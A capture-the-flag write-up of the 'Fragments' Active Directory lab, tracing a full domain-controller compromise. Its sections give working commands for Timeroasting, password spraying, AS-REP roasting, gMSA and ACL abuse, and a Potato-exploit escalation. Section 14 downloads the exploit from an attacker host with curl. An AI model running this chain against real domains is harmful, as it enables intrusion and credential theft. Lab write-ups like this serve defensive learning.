# Fragments - Hard AD

## Challenge Information

| Field | Details |
|---|---|
| Platform | HackSmarter |
| Challenge | Fragments |
| Difficulty | Hard |
| Category | Active Directory |
| Target IP | `10.1.5.163` |
| Domain | `fragments.local` |
| Domain Controller | `DC01.fragments.local` |
| Operating System | Windows Server 2025 (Build 26100) |

**Objective:** Compromise the in-scope domain controller through initial access, lateral movement, and privilege escalation, then retrieve both flags.

---

## 1. Reconnaissance

### 1.1 Port Scanning

I started by scanning the target using RustScan with Nmap service and default script detection.

```bash
rustscan -a 10.1.5.163 -- -sC -sV
```

The scan identified a Windows Server 2025 domain controller (Build 26100), with the hostname `DC01` and domain `fragments.local`.

The following ports were particularly interesting:

| Port | Service | Description |
|---|---|---|
| 53 | DNS | Domain name resolution |
| 88 | Kerberos | Active Directory authentication |
| 135 | MSRPC | Microsoft RPC |
| 139 | NetBIOS | SMB over NetBIOS |
| 389 | LDAP | Directory services |
| 445 | SMB | File sharing |
| 464 | Kerberos | Password change |
| 636 | LDAPS | LDAP over TLS |
| 3268 | Global Catalog | Active Directory |
| 3269 | Global Catalog SSL | Active Directory |
| 3389 | RDP | Remote Desktop |
| 5985 | WinRM | Windows Remote Management |
| 9389 | ADWS | Active Directory Web Services |
| 111 | RPCBind | RPC service discovery |
| 2049 | NFS | Network File System |

![alt text](image-1.png)

The most interesting discovery was the NFS service exposed on port 2049. An NFS export on a domain controller is unusual and potentially exposes sensitive information.

SMB signing was enabled and required. Null authentication was permitted, but it did not expose anything useful in this environment.

**Note:** The TCP scan does not enumerate UDP services. This is relevant later because the Windows Time service operates over UDP/123 and provides an opportunity for Timeroasting.

### 1.2 Configure Host Resolution

I added the domain controller to `/etc/hosts`:

```bash
echo "10.1.5.163 DC01.fragments.local fragments.local DC01" | sudo tee -a /etc/hosts
```

## 2. NFS Enumeration

I checked the available NFS exports:

```bash
showmount -e 10.1.5.163
```

The server exposed an export named `/incidents`.

I mounted the share:

```bash
sudo mkdir -p /mnt/nfs_share

sudo mount -t nfs 10.1.5.163:/incidents /mnt/nfs_share -o vers=3,nolock

ls -la /mnt/nfs_share
```

The directory contained two incident response reports:

```text
IR_20260122_ACC.log
IR_20260202_FRG0310.log
```
![alt text](image.png)

I inspected both files:

```bash
sudo cat /mnt/nfs_share/IR_20260122_ACC.log
sudo cat /mnt/nfs_share/IR_20260202_FRG0310.log
```

![alt text](image-2.png)

The first report, `IR_20260122_ACC.log`, mentioned that an administrator might have modified an account attribute incorrectly, causing the account to stop working.

This suggested that the account could still have a valid password but be prevented from authenticating by an Active Directory attribute.

One possible attribute was `logonHours`, which controls the hours during which an account is permitted to authenticate.

The second report, `IR_20260202_FRG0310.log`, mentioned a workstation named:

```text
FRG0310.fragments.local
```

This provided a potential machine account name:

```text
FRG0310$
```

These incident reports provided two important clues for the next stages.

## 3. Timeroasting - Initial Credential Discovery

Timeroasting abuses the way Windows domain controllers handle MS-SNTP authentication.

A client can submit an arbitrary RID in an MS-SNTP request. The domain controller uses the corresponding account's NT hash to generate an MD5-based response. The resulting value can be captured and subjected to offline password cracking.

This technique is particularly interesting when an administrator has manually configured a machine account password instead of allowing Windows to generate a strong random password.

I used NetExec to enumerate Timeroast hashes:

```bash
nxc smb 10.1.5.163 -M timeroast
```

![alt text](image-3.png)

I saved the recovered hashes:

```bash
nxc smb 10.1.5.163 -M timeroast 2>/dev/null | grep 'sntp-ms' | awk '{print $NF}' > timeroast.txt
```

Next, I used Hashcat with mode `31300` and the RockYou wordlist:

```bash
hashcat -m 31300 timeroast.txt /usr/share/wordlists/rockyou.txt --username
```

One hash was successfully cracked.

To identify the corresponding RID and plaintext password:

```bash
hashcat -m 31300 timeroast.txt /usr/share/wordlists/rockyou.txt --username --show
```

The result:

```text
1103:$sntp-ms$44dea80ccf72122563fec4a210fb2494$...:supercalifradualisticexpialidoutious
```
![alt text](image-4.png)

The recovered password was:

```text
supercalifradualisticexpialidoutious
```

The RID was `1103`.

Based on the hostname discovered in the second incident report, I identified the account as `FRG0310$`.

I verified the credentials using NetExec:

```bash
nxc smb DC01.fragments.local \
  -u 'FRG0310$' \
  -p 'supercalifradualisticexpialidoutious'
```

Authentication was successful:

```text
[+] fragments.local\FRG0310$:supercalifradualisticexpialidoutious
```

![alt text](image-5.png)

**Finding:** I obtained valid domain credentials through Timeroasting without being provided with an initial username or password.

A machine account is still an Active Directory security principal. It can authenticate to the domain and access resources permitted to authenticated domain principals, including SYSVOL.

## 4. SYSVOL Enumeration - Group Policy Preferences

With valid machine account credentials, I enumerated SMB shares:

```bash
nxc smb DC01.fragments.local \
  -u 'FRG0310$' \
  -p 'supercalifradualisticexpialidoutious' \
  --shares
```

I also checked for Group Policy Preferences credentials:

```bash
nxc smb DC01.fragments.local \
  -u 'FRG0310$' \
  -p 'supercalifradualisticexpialidoutious' \
  -M gpp_password
```

![alt text](image-6.png)

The module identified a `Groups.xml` file but did not return a decrypted password.

This happened because the password was not stored in the traditional `cpassword` attribute.

I downloaded the XML file directly from SYSVOL:

```bash
smbclient //DC01.fragments.local/SYSVOL \
  -U 'FRG0310$%supercalifradualisticexpialidoutious' \
  -c 'cd fragments.local/Policies/{EDFFE4E4-762D-47E5-85E7-B52950A90149}/Machine/Preferences/Groups; get Groups.xml'
```

I inspected its contents:

```bash
cat Groups.xml
```

The XML contained the following relevant attribute:

```xml
<Properties action="U" newName="" description="ESwXHXweG!" ... groupName="FRG-Admin"/>
```
![alt text](image-7.png)

The password was stored directly in the `description` attribute.

Unlike the traditional GPP vulnerability involving an encrypted `cpassword` value, this password was stored in cleartext in a free-text field.

Because SYSVOL is readable by authenticated domain principals, the credential was accessible using the compromised machine account.

**Recovered password:**

```text
ESwXHXweG!
```

**Finding:** Automated GPP enumeration tools may focus on `cpassword` and overlook sensitive information stored in other XML attributes. Manually inspecting the raw XML can reveal credentials that automated checks miss.

## 5. Password Spraying - Initial Foothold

I enumerated domain users:

```bash
nxc smb DC01.fragments.local \
  -u 'FRG0310$' \
  -p 'supercalifradualisticexpialidoutious' \
  --users
```

I also checked the domain password policy:

```bash
nxc smb DC01.fragments.local \
  -u 'FRG0310$' \
  -p 'supercalifradualisticexpialidoutious' \
  --pass-pol
```
![alt text](image-8.png)

The domain had no account lockout threshold.

I created a username list containing the discovered accounts:

```bash
printf 'o.rodrigo\nj.woods\nd.goggins\nc.white\nsharedadmin\n' > users.txt
```

Then I performed a password spray using the password recovered from `Groups.xml`:

```bash
nxc ldap DC01.fragments.local -u users.txt -p 'ESwXHXweG!'
```

The result showed that `c.white` accepted the password:

```text
[+] fragments.local\c.white:ESwXHXweG!
```

I now had valid credentials for the domain user `c.white`.

## 6. Initial Access - WinRM

WinRM was accessible on port 5985, so I used Evil-WinRM to establish an interactive session:

```bash
evil-winrm -i DC01.fragments.local \
  -u c.white \
  -p 'ESwXHXweG!'
```

After obtaining a shell, I navigated to the user's Desktop:

```powershell
dir C:\Users\c.white\Desktop
```

I retrieved the user flag:

```powershell
type C:\Users\c.white\Desktop\user.txt
```

**User Flag:**

```text
HSM{W00000AHT1M3R04ST1NG****
```

![alt text](image-9.png)

## 7. Opera GX - Browser Profile Credential Discovery

After obtaining the user flag, I continued enumerating the compromised user's environment.

I discovered an Opera GX profile under:

```text
C:\Users\c.white\AppData\Roaming\Opera GX Stable
```

Since Opera GX is Chromium-based, its profile may contain useful information, including browsing history, bookmarks, saved credentials, and application preferences.

I searched the profile for files containing the keyword `password`:

```powershell
Get-ChildItem -Path "C:\Users\c.white\AppData\Roaming\Opera GX Stable" -Recurse -File -ErrorAction SilentlyContinue |
  Where-Object { $_.FullName -notlike "*\Extensions\*" } |
  Select-String -Pattern "password" -List |
  Select-Object -ExpandProperty Path
```

![alt text](image-10.png)

I also inspected the browser bookmarks:

```powershell
type "C:\Users\c.white\AppData\Roaming\Opera GX Stable\Default\Bookmarks"
```
![alt text](image-12.png)
The bookmarks JSON contained a URL with a `vaultData` query parameter.

The parameter contained Base64-encoded JSON data describing a password vault.

The payload was labelled:

```json
{
  "encryption": "AES-256-GCM"
}
```

However, the data itself was accessible through Base64 decoding. Base64 is an encoding mechanism, not encryption.

I extracted and decoded the parameter:

```bash
echo 'BASE64_VALUE' | base64 -d | jq .
```

To extract the username and password pairs:

```bash
echo 'BASE64_VALUE' | base64 -d |
  jq -r '.passwords[] | "\(.username):\(.password)"'
```

![alt text](image-11.png)

The vault contained two additional domain credentials:

| Username | Password |
|---|---|
| `j.woods` | `hpFqULtQoY!` |
| `d.goggins` | `HiO5n449W36!` |

I now had two additional sets of credentials without needing to decrypt the browser's DPAPI-protected Login Data database.

**Finding:** Sensitive information stored in URL query parameters can be exposed through browser bookmarks and other logging or referral mechanisms.

## 8. ACL Abuse - Write Access to userAccountControl

I tested the newly recovered credentials.

The account `j.woods` authenticated successfully, while `d.goggins` did not.

![alt text](image-13.png)

I started by checking the permissions associated with `j.woods`:

```bash
nxc smb DC01.fragments.local -u j.woods -p 'hpFqULtQoY!'
```

Then I used bloodyAD to enumerate writable permissions:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'j.woods' \
  -p 'hpFqULtQoY!' \
  get writable --detail
```

![alt text](image-14.png)

The output showed that `j.woods` had write access to the `userAccountControl` attribute of `o.rodrigo`.

The `userAccountControl` attribute is a bitmask that controls various account properties, including:

- `DONT_REQ_PREAUTH`: Disables Kerberos pre-authentication.
- `ACCOUNTDISABLE`: Disables an account.
- `TRUSTED_FOR_DELEGATION`: Enables unconstrained delegation.
- `PASSWD_NOTREQD`: Indicates that a password is not required.

Write access to this attribute can therefore provide several opportunities for account manipulation.

I first inspected the current value:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'j.woods' \
  -p 'hpFqULtQoY!' \
  get object o.rodrigo --attr userAccountControl
```

I enabled Kerberos pre-authentication bypass:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'j.woods' \
  -p 'hpFqULtQoY!' \
  add uac o.rodrigo -f DONT_REQ_PREAUTH
```
![alt text](image-15.png)

Next, I attempted to retrieve an AS-REP hash:

```bash
impacket-GetNPUsers fragments.local/j.woods:'hpFqULtQoY!' \
  -dc-ip 10.1.5.163 \
  -request
```

However, the command returned:

```text
No entries found
```

![alt text](image-16.png)

After investigating the account attributes, I discovered that `o.rodrigo` also had the `ACCOUNTDISABLE` flag set.

This explained the failure: the account was disabled, so it was excluded from the AS-REP roasting query.

I used the same write permission to re-enable the account:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'j.woods' \
  -p 'hpFqULtQoY!' \
  remove uac o.rodrigo -f ACCOUNTDISABLE
```

I verified the updated attribute:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'j.woods' \
  -p 'hpFqULtQoY!' \
  get object o.rodrigo --attr userAccountControl
```

![alt text](image-17.png)

Now I requested the AS-REP hash:

```bash
impacket-GetNPUsers fragments.local/j.woods:'hpFqULtQoY!' \
  -dc-ip 10.1.5.163 \
  -request -format hashcat -outputfile asrep.txt
```

![alt text](image-18.png)

I cracked the hash using Hashcat mode 18200:

```bash
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

The recovered password was:

```text
nohacking!
```

**Finding:** Write access to `userAccountControl` allowed me to manipulate another user's authentication settings, re-enable the account, and make it vulnerable to AS-REP roasting.

## 9. gMSA Password Extraction - PROD$

With the credentials for `o.rodrigo`, I checked its group memberships:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'o.rodrigo' \
  -p 'nohacking!' \
  get object o.rodrigo --attr memberOf
```

The account was a member of the `Management` group.

I then enumerated accessible Group Managed Service Accounts:

```bash
nxc ldap DC01.fragments.local \
  -u 'o.rodrigo' \
  -p 'nohacking!' \
  --gmsa
```

![alt text](image-19.png)

The output revealed that the `Management` group could read the password of the gMSA account `PROD$`.

The gMSA password is stored in the `msDS-ManagedPassword` attribute. The account's permissions determine which principals are allowed to retrieve this password.

Since `o.rodrigo` belonged to the authorized group, I could retrieve the gMSA password material and its associated NTLM hash.

I then used the recovered NTLM hash with bloodyAD to enumerate writable permissions:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'PROD$' \
  -p ':4cda7dc98199b742592c9da1b202415f' \
  get writable --detail
```

![alt text](image-20.png)

The output revealed that `PROD$` had write access to the `logonHours` attribute of `d.goggins`.

This was particularly interesting because I already had a valid password for `d.goggins` from the Opera GX vault, but the account had previously failed authentication.

## 10. logonHours Manipulation - Restoring d.goggins

I inspected the `logonHours` attribute:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'PROD$' \
  -p ':4cda7dc98199b742592c9da1b202415f' \
  get object d.goggins --attr logonHours
```
![alt text](image-21.png)

The attribute was empty, meaning that the account was not permitted to authenticate during any hour of the week.

The `logonHours` attribute uses a 21-byte binary value representing 168 hours across seven days.

A value containing twenty-one `0xFF` bytes allows authentication at all hours.

I generated the Base64 representation:

```bash
echo '////////////////////////////' | base64 -d | xxd
```

Then I updated the attribute:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'PROD$' \
  -p ':4cda7dc98199b742592c9da1b202415f' \
  set object d.goggins logonHours \
  -v '////////////////////////////' --raw --b64
```

![alt text](image-22.png)

I tested the previously recovered credentials:

```bash
nxc smb DC01.fragments.local -u d.goggins -p 'HiO5n449W36!'
```

![alt text](image-23.png)

Authentication was now successful.

This confirmed the clue from the first incident response report.

The password had always been valid. The account was simply prevented from authenticating because its `logonHours` attribute had been incorrectly configured.

**Finding:** An account can be effectively disabled without setting `ACCOUNTDISABLE`. Incorrect `logonHours` configuration can silently prevent authentication while leaving the password and account status unchanged.

## 11. ACL Abuse - AddSelf, GenericAll, and Password Reset

With valid credentials for `d.goggins`, I inspected its group memberships:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'd.goggins' \
  -p 'HiO5n449W36!' \
  get object d.goggins --attr memberOf
```

![alt text](image-24.png)

The account belonged to the `SOC` group.

I inspected the security descriptor of `ADMINACCS`:

![alt text](image-25.png)

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'd.goggins' \
  -p 'HiO5n449W36!' \
  get object ADMINACCS --attr nTSecurityDescriptor
```

![alt text](image-26.png)

I also resolved the relevant SID:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'd.goggins' \
  -p 'HiO5n449W36!' \
  get object 'S-1-5-21-3275341620-3805095188-2924338001-1602' \
  --attr sAMAccountName
```
![alt text](image-27.png)

The permissions revealed the following relationship:

```text
d.goggins -> SOC -> AddSelf -> ADMINACCS
```

The `SOC` group had the `AddSelf` permission on `ADMINACCS`, allowing members to add themselves to the group.

I used this permission to add `d.goggins`:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'd.goggins' \
  -p 'HiO5n449W36!' \
  add groupMember ADMINACCS d.goggins
```
![alt text](image-28.png)

I verified the membership:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'd.goggins' \
  -p 'HiO5n449W36!' \
  get object ADMINACCS --attr member
```

Next, I inspected the security descriptor of `sharedadmin`:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'd.goggins' \
  -p 'HiO5n449W36!' \
  get object sharedadmin --attr nTSecurityDescriptor
```

The `ADMINACCS` group had `GenericAll` permissions over `sharedadmin`.

I resolved the associated SID:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'd.goggins' \
  -p 'HiO5n449W36!' \
  get object 'S-1-5-21-3275341620-3805095188-2924338001-3601' \
  --attr sAMAccountName
```

Since `d.goggins` was now a member of `ADMINACCS`, I could reset the password of `sharedadmin`:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'd.goggins' \
  -p 'HiO5n449W36!' \
  set password sharedadmin 'P@$$word123!'
```
![alt text](image-29.png)

The resulting attack path was:

```text
d.goggins
    |
    v
SOC
    |
    | AddSelf
    v
ADMINACCS
    |
    | GenericAll
    v
sharedadmin
    |
    v
Password Reset
```

**Finding:** Combining `AddSelf` and `GenericAll` permissions allowed me to escalate from a regular domain user to control another privileged account.

## 12. Protected Users - Kerberos Authentication

I tested the new credentials:

```bash
nxc smb DC01.fragments.local \
  -u 'sharedadmin' \
  -p 'P@$$word123!'
```

However, authentication failed.

I checked the account's group memberships:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'sharedadmin' \
  -p 'P@$$word123!' \
  get object sharedadmin --attr memberOf
```

![alt text](image-30.png)

The account was a member of `Protected Users`.

This group enforces additional authentication restrictions, including:

- NTLM authentication is not permitted.
- DES and RC4 Kerberos encryption are not permitted.
- Credential delegation is restricted.
- TGT lifetime is limited to four hours and tickets cannot be renewed.

This explained why the credentials worked conceptually but failed through tools using NTLM authentication.

I requested a Kerberos TGT using the new password:

```bash
impacket-getTGT fragments.local/sharedadmin:'P@$$word123!' \
  -dc-ip 10.1.5.163
```

![alt text](image-31.png)

I configured the resulting ticket:

```bash
export KRB5CCNAME=sharedadmin.ccache
```

Using Kerberos authentication, I removed `sharedadmin` from the `Protected Users` group:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u sharedadmin \
  -k \
  remove groupMember "Protected Users" sharedadmin
```

I tested NTLM authentication again:

```bash
nxc smb DC01.fragments.local \
  -u 'sharedadmin' \
  -p 'P@$$word123!'
```

![alt text](image-32.png)

Authentication now succeeded.

**Finding:** The failed authentication was caused by group membership restrictions rather than an incorrect password. Using Kerberos allowed me to manage the account's group membership and remove the restriction.

## 13. Account Operators - Local Privilege Escalation Preparation

With access to `sharedadmin`, I enumerated writable group permissions:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'sharedadmin' \
  -p 'P@$$word123!' \
  get writable --otype group
```
![alt text](image-33.png)

The account was a member of `Account Operators`.

This built-in group has extensive permissions to manage users and groups, although certain protected administrative groups are excluded through AdminSDHolder.

Among the writable groups, two were particularly interesting:

- `IIS_IUSRS`
- `Remote Management Users`

I added `sharedadmin` to both groups:

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'sharedadmin' \
  -p 'P@$$word123!' \
  add groupMember 'IIS_IUSRS' sharedadmin
```

```bash
bloodyAD -d fragments.local \
  --host DC01.fragments.local \
  -u 'sharedadmin' \
  -p 'P@$$word123!' \
  add groupMember 'Remote Management Users' sharedadmin
```

![alt text](image-34.png)

I then established an Evil-WinRM session:

```bash
evil-winrm -i DC01.fragments.local \
  -u sharedadmin \
  -p 'P@$$word123!'
```

Inside the session, I checked the available privileges:

```powershell
whoami /priv
```

![alt text](image-35.png)

The output showed that `SeImpersonatePrivilege` was enabled.

This was the key to the final privilege escalation.

## 14. SeImpersonatePrivilege - SYSTEM Privilege Escalation

The `IIS_IUSRS` group is particularly interesting because Windows security policies commonly assign `SeImpersonatePrivilege` to this group.

By adding `sharedadmin` to `IIS_IUSRS`, I obtained the ability to impersonate authenticated client tokens.

The Potato family of exploits abuses this privilege by coercing a privileged Windows service into authenticating to a local listener. The exploit then impersonates the resulting SYSTEM token and launches a process with elevated privileges.

Precompiled SigmaPotato and GodPotato binaries were blocked by Defender in this environment.

The working approach was to use CrystalPotato, a port of the GodPotato technique compatible with the target environment.

Github: https://github.com/ricardojoserf/CrystalPotato/releases/tag/v1.0 

On my attacker machine, I started a simple HTTP server:

```bash
python3 -m http.server 8000
```

Inside the Evil-WinRM session, I downloaded the binary:

```powershell
cd C:\Users\sharedadmin\Documents

curl.exe http://10.200.151.192:8000/CrystalPotato.exe -o CrystalPotato.exe
```

![alt text](image-36.png)

I executed the exploit to add `sharedadmin` to the local Administrators group:

![alt text](image-37.png)

```powershell
.\CrystalPotato.exe -c "net localgroup administrators sharedadmin /add"
```

![alt text](image-38.png)

The command completed successfully.

I reconnected to WinRM and verified the group membership:

```powershell
net localgroup administrators
```

![alt text](image-39.png)

The output confirmed that `sharedadmin` was now a member of the local Administrators group.

Since the target was a domain controller, compromising its local Administrators group effectively meant compromising the domain controller itself.

Finally, I retrieved the root flag:

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

![alt text](image-40.png)

**Finding:** Combining Account Operators membership, write access to the `IIS_IUSRS` group, and `SeImpersonatePrivilege` resulted in SYSTEM-level access to the domain controller.

---

## 15. Attack Chain Summary

The complete attack chain was:

```text
NFS Enumeration
      |
      v
Incident Reports
      |
      v
Timeroasting
      |
      v
FRG0310$ Credentials
      |
      v
SYSVOL Enumeration
      |
      v
Cleartext Password in Groups.xml
      |
      v
Password Spraying
      |
      v
c.white - WinRM
      |
      v
Opera GX Browser Bookmarks
      |
      v
Vault Credential Extraction
      |
      v
j.woods
      |
      v
Write userAccountControl
      |
      v
AS-REP Roasting
      |
      v
o.rodrigo
      |
      v
gMSA Password Extraction
      |
      v
PROD$ - Pass the Hash
      |
      v
Write logonHours
      |
      v
d.goggins
      |
      v
SOC - AddSelf
      |
      v
ADMINACCS
      |
      v
GenericAll - sharedadmin
      |
      v
Password Reset
      |
      v
Protected Users Removal
      |
      v
Account Operators
      |
      v
IIS_IUSRS Membership
      |
      v
SeImpersonatePrivilege
      |
      v
CrystalPotato
      |
      v
SYSTEM - Domain Controller Compromised
```

## 17. Key Takeaways

This challenge demonstrates how several seemingly unrelated Active Directory misconfigurations can be chained together to achieve complete domain compromise.

The most important findings were:

1. **Exposed NFS shares:** Incident response reports disclosed useful information about the environment and its accounts.
2. **Timeroasting:** A manually configured machine account password allowed offline cracking and initial domain access.
3. **Cleartext credentials in SYSVOL:** A password stored in a Group Policy XML description attribute bypassed conventional GPP password detection.
4. **Browser data exposure:** Sensitive credentials were stored in a Base64-encoded URL parameter inside browser bookmarks.
5. **Weak ACL configuration:** Write access to `userAccountControl` enabled targeted AS-REP roasting.
6. **Overly permissive gMSA access:** Membership in the Management group exposed the password material of a privileged service account.
7. **Misconfigured logonHours:** An otherwise valid account was prevented from authenticating through an incorrectly configured attribute.
8. **ACL chaining:** `AddSelf` and `GenericAll` permissions enabled control over a more privileged account.
9. **Protected Users restrictions:** Kerberos authentication provided a way to manage an account that rejected NTLM authentication.
10. **Account Operators abuse:** The ability to modify built-in group membership exposed `SeImpersonatePrivilege`, ultimately leading to SYSTEM access.

The challenge highlights that Active Directory compromise does not always depend on a single critical vulnerability. Multiple small configuration mistakes, excessive permissions, and exposed credentials can combine into a complete domain compromise.